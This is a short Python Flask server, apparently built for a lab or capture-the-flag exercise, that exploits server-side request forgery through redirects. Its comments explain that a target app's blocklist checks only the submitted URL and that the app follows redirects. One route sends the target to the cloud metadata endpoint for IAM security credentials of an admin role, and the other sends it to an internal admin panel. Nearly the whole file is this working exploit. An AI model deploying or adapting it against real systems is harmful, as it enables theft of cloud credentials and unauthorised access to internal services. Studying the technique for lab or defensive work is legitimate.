from flask import Flask, redirect

app = Flask(__name__)

@app.route('/bypass')
def bypass():
    # Redirects to the metadata endpoint
    # The blocklist checks the INPUT url (this service's address)
    # allow_redirects=True in vulnerable-app means it follows
    # this redirect automatically — landing on 169.254.169.254
    # even though that was never in the original request URL
    return redirect(
        "http://169.254.169.254/latest/meta-data/iam/security-credentials/CorpNet-EC2-AdminRole",
        code=302
    )

@app.route('/bypass-admin')
def bypass_admin():
    # Same technique but redirects to internal admin panel
    return redirect(
        "http://internal-admin:5000/",
        code=302
    )

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=6000)